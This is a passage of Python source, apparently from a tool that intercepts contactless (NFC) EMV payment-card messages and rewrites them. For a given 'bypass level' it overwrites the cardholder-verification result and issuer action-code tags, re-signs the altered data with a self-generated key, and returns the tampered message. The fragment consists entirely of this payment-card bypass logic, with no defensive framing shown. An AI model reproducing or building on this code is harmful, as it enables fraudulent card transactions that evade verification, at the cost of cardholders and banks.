    elif bypass_level == 3:
        tlvs = replace_tlv_value(tlvs, '9F34', '010000')
        tlvs = replace_tlv_value(tlvs, '9F0D', '000000')
        key_path = '/tmp/emv/private.pem'
        private_key = load_or_generate_private_key(key_path)
        unsigned_data = build_tlv(tlvs)
        logger(f"Unsigned data length: {len(unsigned_data)}")
        signature = sign_data(unsigned_data, private_key)
        logger(f"Generated signature length: {len(signature)}")
        tlvs = add_signature_to_tlvs(tlvs, signature)
    else:
        tlvs = bypass_tlv_modifications(tlvs, scheme, terminal_type)
    modified_emv = build_tlv(tlvs)
    logger("Modified NFC data: " + hexlify(modified_emv).decode().upper())
    logger("NFC data processed successfully.")
    modified_message = NFCData()
    modified_message.data = modified_emv
    return modified_message.SerializeToString()